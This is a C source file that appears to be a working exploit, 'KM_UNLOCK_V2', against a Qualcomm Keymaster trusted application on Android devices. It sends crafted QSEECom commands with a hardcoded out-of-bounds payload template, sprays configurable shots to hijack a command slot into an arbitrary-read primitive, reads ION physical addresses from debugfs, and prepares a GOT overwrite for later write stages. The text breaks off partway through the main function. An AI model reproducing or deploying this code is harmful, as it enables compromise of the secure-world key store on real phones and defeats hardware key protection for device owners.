typedef unsigned int u32;
typedef unsigned long long u64;
typedef unsigned char u8;
extern long write(int, const void *, unsigned long);
extern long read(int, void *, unsigned long);
extern int open(const char *, int, ...);
extern int close(int);
extern void *memset(void *, int, unsigned long);
extern void *memcpy(void *, const void *, unsigned long);
extern int memcmp(const void *, const void *, unsigned long);
int QSEECom_start_app(void **handle, const char *filepath, const char *app_name, u32 sb_size);
int QSEECom_send_cmd(void *handle, void *send_buf, u32 sbuf_len, void *resp_buf, u32 rbuf_len);

#define REQ10B_LEN 1234
#define W_OFF 1088
#define X_OFF 1077
#define TILE_LW 144
#define SLOT_10B_VA 0x2e038ULL

static inline void clean_inv(const void *p) { __asm__ volatile("dc civac, %0" :: "r"(p) : "memory"); }
static void flush_range(void *p, u32 n) {
    u64 a = ((u64)p) & ~63ULL, e = ((u64)p + n + 63) & ~63ULL;
    for (u64 x = a; x < e; x += 64) clean_inv((void*)x);
    __asm__ volatile("dsb ish" ::: "memory");
}
static long sys_getpid(void) {
    long ret;
    __asm__ volatile("mov x8, #172\n\tsvc #0\n\tmov %0, x0" : "=r"(ret) :: "x8", "x0", "memory");
    return ret;
}
static void sleep_ms_safe(long ms) {
    struct { long sec; long nsec; } ts;
    ts.sec = ms / 1000; ts.nsec = (ms % 1000) * 1000000L;
    register long x0 __asm__("x0") = (long)&ts;
    register long x1 __asm__("x1") = 0;
    register long x8 __asm__("x8") = 101;
    __asm__ volatile("svc #0" : "+r"(x0) : "r"(x1), "r"(x8) : "memory");
}
static int access_f(const char *p, int mode) {
    register long x0 __asm__("x0") = -100;
    register long x1 __asm__("x1") = (long)p;
    register long x2 __asm__("x2") = mode;
    register long x8 __asm__("x8") = 48;
    __asm__ volatile("svc #0" : "+r"(x0) : "r"(x1), "r"(x2), "r"(x8) : "memory");
    return (int)x0;
}

static void log_s(const char *s) { u32 n = 0; while (s[n]) n++; write(2, s, n); }
static void log_hex(const char *tag, u64 v) {
    char b[160]; u32 n = 0;
    while (tag[n] && n < 100) { b[n] = tag[n]; n++; }
    b[n++] = '='; b[n++] = '0'; b[n++] = 'x';
    for (int i = 15; i >= 0; i--) { u32 nib = (v >> (i*4)) & 0xf; b[n++] = nib < 10 ? ('0' + nib) : ('a' + nib - 10); }
    b[n++] = '\n'; write(2, b, n);
}
static void log_sdec(const char *tag, long v) {
    char b[160]; u32 n = 0;
    while (tag[n] && n < 100) { b[n] = tag[n]; n++; }
    if (v < 0) { b[n++] = '-'; v = -v; }
    char tmp[24]; u32 t = 0;
    if (v == 0) tmp[t++] = '0';
    while (v > 0 && t < 22) { tmp[t++] = '0' + (v % 10); v /= 10; }
    while (t > 0) b[n++] = tmp[--t];
    b[n++] = '\n'; write(2, b, n);
}

static const u8 REQ10B_TPL[REQ10B_LEN] = {
0x0b,0x01,0x00,0x00,0x01,0x00,0x00,0x00,0x40,0x00,0x00,0x00,0x01,0x00,0x00,0x00,0x80,0x00,0x00,0x00,0x52,0x04,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x02,0x00,0x00,0x10,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x30,0x82,0x04,0x4e,0x02,0x01,0x00,0x30,0x0d,0x06,0x09,0x2a,0x86,0x48,0x86,0xf7,0x0d,0x01,0x01,0x01,0x05,0x00,0x04,0x82,0x04,0x38,0x30,0x82,0x04,0x34,0x02,0x01,0x00,0x02,0x82,0x01,0x40,0x41,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x11,0x02,0x03,0x01,0x00,0x01,0x02,0x82,0x01,0x40,0x42,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x22,0x02,0x40,0x43,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x44,0x02,0x81,0x90,0x45,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x46,0x02,0x38,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x1c,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x02,0x81,0x90,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x01,0x00,0x00,0x00,0x03,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x38,0xe0,0x02,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x10,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x02,0x00
};

struct Shot { u32 X; u32 b; };
struct Cfg {
    u32 magic;
    u32 mode;         // 0 = probe+cleanup-free exit on hit (NO GOT/202), 1 = +GOT patch + Stage A read-only (then exit -> PC reboots), 3 = mode1 + wait GO + Stage B write
    u32 N_open;
    u32 n_ab;
    u32 ab_order[8];
    u32 n_shots;
    struct Shot shots[512];
};
_Static_assert(sizeof(struct Cfg) == 4148, "cfg_size_must_be_4148");

static void *g_h = 0;
static u8 *g_sbuf = 0, *g_rbuf = 0, *g_P = 0;
static u8 g_KB[1024];
static u32 g_kbl = 0;
static u64 g_toks[16];
static int g_open[16];
static u8 g_req10b[REQ10B_LEN];
static u64 g_last_open_tok = 0;
static long g_last_open_r0 = 0;

static int send_raw(const u8 *req, u32 clen, u32 rsplen, const u8 *rbuf_init) {
    if (clen <= 0x4000) memset(g_sbuf, 0, 0x4000);
    memcpy(g_sbuf, req, clen);
    if (rbuf_init) memcpy(g_rbuf, rbuf_init, rsplen);
    else memset(g_rbuf, 0xAA, rsplen);
    flush_range(g_sbuf, clen);
    flush_range(g_rbuf, rsplen);
    int ret = QSEECom_send_cmd(g_h, g_sbuf, clen, g_rbuf, rsplen);
    flush_range(g_rbuf, rsplen);
    flush_range(g_sbuf, clen);
    return ret;
}

static void build_req10f(u8 *r, u32 *out_clen) {
    u32 kb_off = 0x20;
    u32 tag_off = (kb_off + g_kbl + 7) & ~7u;
    u32 cmdlen = tag_off + 24 + 0x40;
    memset(r, 0, cmdlen);
    *(u32*)(r + 0) = 0x10f; *(u32*)(r + 4) = 3; *(u32*)(r + 8) = kb_off; *(u32*)(r + 12) = g_kbl;
    *(u32*)(r + 16) = tag_off; *(u32*)(r + 20) = 2;
    memcpy(r + kb_off, g_KB, g_kbl);
    *(u32*)(r + tag_off + 0) = 0x10000001; *(u32*)(r + tag_off + 4) = 3; *(u32*)(r + tag_off + 8) = 0;
    *(u32*)(r + tag_off + 12) = 0x20000005; *(u32*)(r + tag_off + 16) = 1; *(u32*)(r + tag_off + 20) = 0;
    *out_clen = cmdlen;
}
static int open10f(void) {
    static u8 rq[0x400]; u32 cl = 0;
    build_req10f(rq, &cl);
    int ret = send_raw(rq, cl, 0x1000, 0);
    u32 r0 = *(u32*)g_rbuf;
    u64 tok = 0; memcpy(&tok, g_rbuf + 8, 8);
    if (ret == 0 && r0 == 0 && tok != 0 && tok != 0xaaaaaaaaaaaaaaaaULL) { g_last_open_tok = tok; return 0; }
    g_last_open_r0 = (long)(int)r0;
    return -1;
}
static int abort113(u64 tok) {
    u8 rq[0x20]; memset(rq, 0, sizeof(rq));
    u32 c = 0x113; memcpy(rq, &c, 4); memcpy(rq + 4, &tok, 8);
    int ret = send_raw(rq, 0x20, 0x1000, 0);
    u32 r0 = *(u32*)g_rbuf;
    return (ret == 0 && r0 == 0) ? 0 : -1;
}

// ar16 via cmd = 0x10b slot (hijacked to 0xa200 once armed): reads 16B at T into sbuf+0x14, returns ret of send_cmd:
static int read_ar16(u64 T, u8 *out16) {
    static u8 rpre[0x1000];
    u8 s10b[0x40];
    memset(rpre, 0, sizeof(rpre));
    memcpy(rpre + 0x208, &T, 8);
    u64 n16 = 16; memcpy(rpre + 0x210, &n16, 8);
    memset(s10b, 0, sizeof(s10b));
    u32 c = 0x10b; memcpy(s10b, &c, 4);
    int ret = send_raw(s10b, 0x40, 0x1000, rpre);
    memcpy(out16, g_sbuf + 0x14, 16);
    return ret;
}

static void fill_10b_probe(u32 X, u32 b, u64 target_ptr) {
    memcpy(g_req10b, REQ10B_TPL, REQ10B_LEN);
    memcpy(g_req10b + X_OFF, &X, 4);
    u32 z32 = 0; memcpy(g_req10b + X_OFF + 4, &z32, 4);
    memset(g_req10b + W_OFF, 0, TILE_LW);
    u32 one32 = 1; memcpy(g_req10b + W_OFF + (0x1d8 - b), &one32, 4); // D[0x1d8]=1 (b <= 0x1dc ensured by caller)
    u32 purp = 3; memcpy(g_req10b + W_OFF + (0x1dc - b), &purp, 4);
    u32 f0 = 0; memcpy(g_req10b + W_OFF + (0x1f4 - b), &f0, 4);
    u64 cv = 0x100000ULL, ov = 0;
    memcpy(g_req10b + W_OFF + (0x240 - b), &target_ptr, 8);
    memcpy(g_req10b + W_OFF + (0x248 - b), &cv, 8);
    memcpy(g_req10b + W_OFF + (0x250 - b), &ov, 8);
}

static int send_111(u64 tok, const u8 *data, u32 n) {
    static u8 rq[0x4000];
    memset(rq, 0, 0x40);
    u32 c = 0x111; memcpy(rq, &c, 4); memcpy(rq + 4, &tok, 8);
    u32 v20 = 0x40; memcpy(rq + 20, &v20, 4); memcpy(rq + 24, &n, 4);
    if (n > 0) memcpy(rq + 0x40, data, n);
    return send_raw(rq, 0x40 + n, 0x1000, 0);
}

static int do_native_202(u32 buf_pa) {
    u8 rq[0x40]; memset(rq, 0, sizeof(rq));
    u32 cmd = 0x202, szp = 0x1000;
    memcpy(rq + 0, &cmd, 4); memcpy(rq + 4, &buf_pa, 4); memcpy(rq + 8, &szp, 4);
    return send_raw(rq, 0x40, 0x1000, 0);
}
static int do_native_203(u32 buf_pa) {
    u8 rq[0x40]; memset(rq, 0, sizeof(rq));
    u32 cmd = 0x203, szp = 0x1000;
    memcpy(rq + 0, &cmd, 4); memcpy(rq + 4, &buf_pa, 4); memcpy(rq + 8, &szp, 4);
    return send_raw(rq, 0x40, 0x1000, 0);
}

static u64 parse_ion_phys_for_pid(long my_pid, u32 *out_sz) {
    static char buf[0x20000];
    int fd = open("/sys/kernel/debug/ion/heaps/qsecom", 0);
    if (fd < 0) return 0;
    long tot = 0;
    while (tot < (long)sizeof(buf) - 1) {
        long n = read(fd, buf + tot, sizeof(buf) - 1 - tot);
        if (n <= 0) break;
        tot += n;
    }
    close(fd);
    buf[tot] = 0;
    long mm = -1;
    for (long i = 0; i + 10 <= tot; i++) {
        if (buf[i] == 'M' && buf[i+1] == 'e' && buf[i+2] == 'm' && buf[i+3] == 'o' && buf[i+4] == 'r' && buf[i+5] == 'y' && buf[i+6] == ' ') mm = i;
    }
    if (mm < 0) return 0;
    long pos = mm;
    while (pos < tot) {
        long ls = pos;
        while (pos < tot && buf[pos] != '\n') pos++;
        long le = pos; pos++;
        long i = ls;
        while (i < le && (buf[i] == ' ' || buf[i] == '\t')) i++;
        if (i >= le || buf[i] < '0' || buf[i] > '9') continue;
        long pid_v = 0;
        while (i < le && buf[i] >= '0' && buf[i] <= '9') { pid_v = pid_v*10 + (buf[i]-'0'); i++; }
        if (pid_v != my_pid) continue;
        long hs = -1;
        for (long k = i; k + 3 < le; k++) {
            if (buf[k] == '0' && buf[k+1] == 'x') {
                long p = k + 2;
                if (p + 1 < le && buf[p] == '0' && buf[p+1] == 'x') p += 2;
                hs = p; break;
            }
        }
        if (hs < 0) continue;
        u64 start = 0; long k = hs;
        while (k < le) {
            char c = buf[k]; u32 d;
            if (c >= '0' && c <= '9') d = c - '0'; else if (c >= 'a' && c <= 'f') d = c - 'a' + 10; else if (c >= 'A' && c <= 'F') d = c - 'A' + 10; else break;
            start = (start << 4) | d; k++;
        }
        long hs2 = -1;
        for (long j = k; j + 3 < le; j++) {
            if (buf[j] == '0' && buf[j+1] == 'x') {
                long p = j + 2;
                if (p + 1 < le && buf[p] == '0' && buf[p+1] == 'x') p += 2;
                hs2 = p; break;
            }
        }
        u64 end_a = 0;
        if (hs2 >= 0) {
            long j = hs2;
            while (j < le) {
                char c = buf[j]; u32 d;
                if (c >= '0' && c <= '9') d = c - '0'; else if (c >= 'a' && c <= 'f') d = c - 'a' + 10; else if (c >= 'A' && c <= 'F') d = c - 'A' + 10; else break;
                end_a = (end_a << 4) | d; j++;
            }
        }
        if (end_a > start) {
            u32 sz = (u32)(end_a - start + 1);
            if (sz >= 0x40000 && sz <= 0x80000 && start < 0xf0000000ULL) { *out_sz = sz; return start; }
        }
    }
    return 0;
}

int main_entry(void) {
    log_s("=== KM_UNLOCK_V2 START ===\n");
    struct Cfg cfg;
    memset(&cfg, 0, sizeof(cfg));
    int cfd = open("/data/local/tmp/km_cfg.bin", 0);
    if (cfd < 0) { log_s("cfg open failed\n"); return 2; }
    long rn = 0;
    while (rn < (long)sizeof(struct Cfg)) { long rr = read(cfd, ((u8*)&cfg) + rn, (long)sizeof(struct Cfg) - rn); if (rr <= 0) break; rn += rr; }
    close(cfd);
    log_sdec("cfg_read_bytes", rn);
    if (rn < (long)sizeof(struct Cfg) || cfg.magic != 0x4b4d4331 || cfg.N_open > 14 || cfg.n_shots > 512 || cfg.n_ab > 8) {
        log_s("cfg bad\n"); return 2;
    }
    log_sdec("mode", cfg.mode); log_sdec("N_open", cfg.N_open); log_sdec("n_shots", cfg.n_shots);

    int sr = QSEECom_start_app(&g_h, "/vendor/firmware_mnt/image", "keymaster64", 0x40000);
    log_sdec("start_app_sr", sr);
    if (sr != 0 || !g_h) return 1;
    g_P = *(u8**)g_h; g_sbuf = g_P + 0x2000; g_rbuf = g_P + 0x10000;
    log_hex("P_base", (u64)g_P);

    u32 ion_sz = 0;
    u64 phys_base = parse_ion_phys_for_pid(sys_getpid(), &ion_sz);
    log_hex("ion_phys_base", phys_base); log_hex("ion_size", ion_sz);

    // 1) Import genuine EC KB (uses original 0x10b before hijack):
    static u8 req_imp[0x80 + 124];
    memset(req_imp, 0, sizeof(req_imp));
    *(u32*)(req_imp + 0) = 0x10b; *(u32*)(req_imp + 4) = 1; *(u32*)(req_imp + 8) = 0x40; *(u32*)(req_imp + 12) = 1;
    *(u32*)(req_imp + 16) = 0x80; *(u32*)(req_imp + 20) = 124;
    *(u32*)(req_imp + 0x40) = 0x10000002; *(u32*)(req_imp + 0x44) = 3;
    u32 hdr[7] = { 0x100, 28, 32, 60, 32, 92, 32 };
    memcpy(req_imp + 0x80, hdr, 28);
    for (int i = 0; i < 32; i++) {
        req_imp[0x80 + 28 + i] = (i == 0) ? 0x01 : 0x11;
        req_imp[0x80 + 60 + i] = (i == 0) ? 0x02 : 0x22;
        req_imp[0x80 + 92 + i] = (i == 0) ? 0x03 : 0x33;
    }
    int reti = send_raw(req_imp, sizeof(req_imp), 0x4000, 0);
    u32 wi = *(u32*)g_rbuf, kbo = 0, kbl = 0;
    memcpy(&kbo, g_rbuf + 8, 4); memcpy(&kbl, g_rbuf + 12, 4);
    log_sdec("import_ret", reti); log_hex("import_r0", wi); log_hex("import_kbl", kbl);
    if (reti != 0 || wi != 0 || kbl == 0 || kbl > 1024 || kbo + kbl > 0x4000) { log_s("import_failed_abort\n"); return 2; }
    g_kbl = kbl; memcpy(g_KB, g_rbuf + kbo, kbl);

    // 2) Open handles:
    int opened = 0;
    for (int i = 0; i < (int)cfg.N_open; i++) {
        g_open[i] = 0;
        if (open10f() != 0) {
            log_sdec("open_fail_at", i); log_hex("open_fail_r0", (u64)g_last_open_r0);
            for (int j = 0; j < opened; j++) if (g_open[j]) abort113(g_toks[j]);
            return 3;
        }
        g_toks[i] = g_last_open_tok; g_open[i] = 1; opened++;
    }
    log_sdec("opened_ok", opened);

    // 3) Choreographed aborts (clean handles before OOB):
    for (int k = 0; k < (int)cfg.n_ab; k++) {
        u32 idx = cfg.ab_order[k];
        if (idx < (u32)opened && g_open[idx]) {
            int ra = abort113(g_toks[idx]);
            log_sdec("ab_idx", idx); log_sdec("ab_rc", ra);
            if (ra != 0) {
                for (int j = 0; j < opened; j++) if (g_open[j]) abort113(g_toks[j]);
                return 3;
            }
            g_open[idx] = 0;
        }
    }

    // 4) Probe shots (W target = 0x2e038 -> 0x10b slot -> ar16 check via 0x26230):
    const u8 EXP_26230[16] = {0x03,0,0,0,0,0,0,0,0x03,0,0,0,0x7c,0,0,0};
    int hit_found = 0;
    u64 hit_tok = 0; u32 hit_X = 0, hit_b = 0, hit_idx = 0;
    long total_111_ok = 0, total_111_err = 0;
    for (u32 s = 0; s < cfg.n_shots && !hit_found; s++) {
        u32 X = cfg.shots[s].X, b = cfg.shots[s].b;
        if (b < 0x1c8 || b > 0x1d8) { log_s("skip_b_out_of_safe_range\n"); continue; }
        if ((s & 63) == 63) log_sdec("progress_s", s);
        fill_10b_probe(X, b, SLOT_10B_VA);
        int ret10 = send_raw(g_req10b, REQ10B_LEN, 0x2000, 0);
        u32 r010 = *(u32*)g_rbuf;
        if (ret10 != 0 || r010 != 0) { log_sdec("bad10_s", s); log_hex("bad10_X", X); log_hex("bad10_b", b); }
        if (ret10 != 0 || r010 != 0) { log_s("10b_err_stop\n"); log_sdec("stopped_after_shot", s); break; }
        long s_ok = 0, s_err = 0; u32 first_err_r0 = 0;
        for (int i = 0; i < (int)cfg.N_open; i++) {
            if (!g_open[i]) continue;
            u8 pl[8]; u64 va = 0xa200ULL; memcpy(pl, &va, 8);
            int ret111 = send_111(g_toks[i], pl, 8);
            u32 r0111 = *(u32*)g_rbuf;
            if (ret111 != 0) {
                log_sdec("transport_err_111_ret", ret111); log_sdec("transport_err_handle_i", i); log_hex("transport_err_tok", g_toks[i]);
                log_hex("transport_err_at_X", X); log_hex("transport_err_at_b", b); log_sdec("transport_err_at_s", s);
                log_s("RESULT=TA_TRANSPORT_ERR_EXIT\n");
                return 5;
            }
            if (r0111 == 0) { s_ok++; total_111_ok++; } else {
                s_err++; total_111_err++;
                log_hex("FIRST_NONZERO_111_at_X", X); log_hex("FIRST_NONZERO_111_b", b); log_hex("FIRST_NONZERO_111_r0", r0111); log_sdec("FIRST_NONZERO_111_i", i); log_sdec("FIRST_NONZERO_111_s", s);
                log_s("STOP_ON_FIRST_NONZERO_111_EXIT\n");
                return 6;
            }
        }
        {
            u8 leak[16];
            int rar = read_ar16(0x26230ULL, leak);
            if (rar == 0) {
                int m_ok = 1;
                for (int q = 0; q < 16; q++) if (leak[q] != EXP_26230[q]) m_ok = 0;
                if (m_ok) {
                    hit_found = 1;
                    for (int i = 0; i < (int)cfg.N_open; i++) {
                        if (g_open[i] && hit_tok == 0) hit_tok = g_toks[i]; // best candidate; vd_hit must belong to armed handle below
                    }
                    // Find which tok is the armed handle? For sequential write any handle armed works, but vd_hit must be THAT handle's VD.
                    // Since only one handle armed D[0x240]=0x2e038, find it via ar after reading Table A: check each candidate's D[0x240]==0x2e038 and D[0x1f4]==0!
                    hit_X = X; hit_b = b; hit_idx = s;
                }
            }
        }
        if (s_err) { log_sdec("s_with_111_err", s); log_sdec("shot111_ok_cnt", s_ok); log_sdec("shot111_err_cnt", s_err); log_hex("s_err_at_X", X); log_hex("s_err_at_b", b); }
        else if (!hit_found) { log_hex("CS_X", X); log_hex("CS_b", b); }
        if (first_err_r0) log_hex("shot_first_111_err_r0", first_err_r0);
    }

    if (!hit_found) {
        log_s("RESULT=MISS_CLEAN\n");
        log_sdec("total_111_ok", total_111_ok); log_sdec("total_111_err", total_111_err);
        return 0;  // syscall 94 exit, no handle close on dirty handles
    }

    // Save HIT summary file for PC pull:
    log_s("RESULT=HIT_10B_SLOT_BOOTSTRAPPED\n");
    u8 slotv[16]; read_ar16(SLOT_10B_VA, slotv);
    u64 slotv64 = 0; memcpy(&slotv64, slotv, 8);
    log_hex("ar_slot_2e038_now", slotv64);

    // Record current GOT[0x300e8] via ar:
    u8 og16[16]; read_ar16(0x300e8ULL, og16);
    u64 orig_got = 0; memcpy(&orig_got, og16, 8);
    log_hex("orig_got_300e8", orig_got);

    if (cfg.mode == 0) {
        // Pure probe mode: stop here, leave RAM patches (0x10b slot = 0xa200) -> clean reboot by PC runner immediately to reset TA cleanly!
        log_s("MODE0_HIT_DONE_RAM_PATCHES_TO_BE_RESET_BY_REBOOT\n");
        return 0;
    }

    // Modes 1 / 3: sequential writer patch of GOT[0x300e8] -> 0xba4c via tok_hit's current D[0x240] + D[0x250]:
    // Find VD_hit from Table A via ar:
    u8 tbl[384]; int ar_tbl_ok = 1;
    for (int o = 0; o < 384; o += 16) {
        if (read_ar16(0x2e8f0ULL + (u64)o, tbl + o) != 0) ar_tbl_ok = 0;
    }
    u64 vd_hit = 0;
    for (int s = 0; s < 16; s++) {
        u64 ts = 0, vd = 0; memcpy(&ts, tbl + s*24, 8); memcpy(&vd, tbl + s*24 + 16, 8);
        if (ts != 0 && vd != 0) {
            int is_open = 0;
            for (int i = 0; i < (int)cfg.N_open; i++) if (g_open[i] && g_toks[i] == ts) is_open = 1;
            if (is_open) {
                u8 dc[48]; read_ar16(vd + 0x240ULL, dc);
                u64 dp240 = 0, dfl = 0; memcpy(&dp240, dc, 8); memcpy(&dfl, dc + (0x1f4 - 0x240 < 0 ? 0 : 0), 8);
                // read flag at vd + 0x1f4 separately below to avoid offset confusion:
                u8 fc[16]; read_ar16(vd + 0x1f0ULL, fc); u32 f1f4 = 0; memcpy(&f1f4, fc + 4, 4);
                if (dp240 == SLOT_10B_VA && f1f4 == 0) { hit_tok = ts; vd_hit = vd; break; }
            }
        }
    }
    log_hex("HIT_tok_confirmed", hit_tok);
    log_sdec("HIT_shot_idx", hit_idx); log_hex("HIT_X", hit_X); log_hex("HIT_b", hit_b);
    log_hex("hit_VD", vd_hit);
    if (!ar_tbl_ok || !vd_hit) { log_s("no_VD_hit_abort_before_patch\n"); return 6; }

    u8 dbuf[64];
